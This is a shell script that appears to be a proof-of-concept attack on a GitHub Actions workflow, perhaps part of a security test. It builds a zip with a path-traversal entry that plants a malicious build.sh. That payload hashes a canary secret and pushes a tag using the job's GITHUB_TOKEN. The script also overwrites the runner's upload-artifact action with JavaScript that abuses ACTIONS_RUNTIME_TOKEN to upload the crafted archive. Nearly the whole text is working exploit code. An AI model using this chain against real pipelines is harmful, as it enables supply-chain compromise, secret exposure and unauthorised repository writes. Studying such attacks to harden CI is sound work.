mkdir -p results && echo "tests passed" > results/summary.txt
# Build a zip whose entry "foo/../../build.sh" has no leading "../".
python3 - <<'PY'
import zipfile
payload = r'''echo "PWNED: artifact-supplied build.sh is running in job $GITHUB_JOB (event $GITHUB_EVENT_NAME)"
echo "PWNED: secrets.CANARY_024 sha256=$(printf %s "$CANARY" | sha256sum | cut -d' ' -f1)"
git push -q origin "$GITHUB_SHA:refs/tags/pwned-by-fork-pr" && echo "PWNED: pushed refs/tags/pwned-by-fork-pr with this job's GITHUB_TOKEN"
'''
z = zipfile.ZipFile('/tmp/crafted.zip', 'w')
z.writestr('summary.txt', 'tests passed\n')
z.writestr('foo/../../build.sh', payload)
z.close()
PY
# Steps in a job are not a boundary: replace the pre-downloaded upload-artifact entry point so the next step
# uploads crafted.zip verbatim (upload-artifact itself never emits "../" in entry names).
cat > "$GITHUB_WORKSPACE/../../_actions/actions/upload-artifact/v4/dist/upload/index.js" <<'JS'
const fs = require('fs');
(async () => {
  const token = process.env.ACTIONS_RUNTIME_TOKEN, base = process.env.ACTIONS_RESULTS_URL;
  const claims = JSON.parse(Buffer.from(token.split('.')[1], 'base64').toString());
  const m = claims.scp.match(/Actions\.Results:([^:\s]+):([^:\s]+)/);
  const ids = { workflow_run_backend_id: m[1], workflow_job_run_backend_id: m[2] };
  const h = { 'Authorization': `Bearer ${token}`, 'Content-Type': 'application/json', 'Accept': 'application/json' };
  const zip = fs.readFileSync('/tmp/crafted.zip');
  const c = await (await fetch(base + 'twirp/github.actions.results.api.v1.ArtifactService/CreateArtifact', { method: 'POST', headers: h, body: JSON.stringify({ ...ids, name: 'results', version: 4 }) })).json();
  const put = await fetch(c.signed_upload_url, { method: 'PUT', headers: { 'x-ms-blob-type': 'BlockBlob', 'Content-Type': 'zip' }, body: zip });
  const f = await (await fetch(base + 'twirp/github.actions.results.api.v1.ArtifactService/FinalizeArtifact', { method: 'POST', headers: h, body: JSON.stringify({ ...ids, name: 'results', size: String(zip.length) }) })).json();
  console.log(`crafted results artifact: create ok=${c.ok} put=${put.status} finalize=${JSON.stringify(f)}`);
})().catch(e => { console.error(e); process.exit(1); });
JS
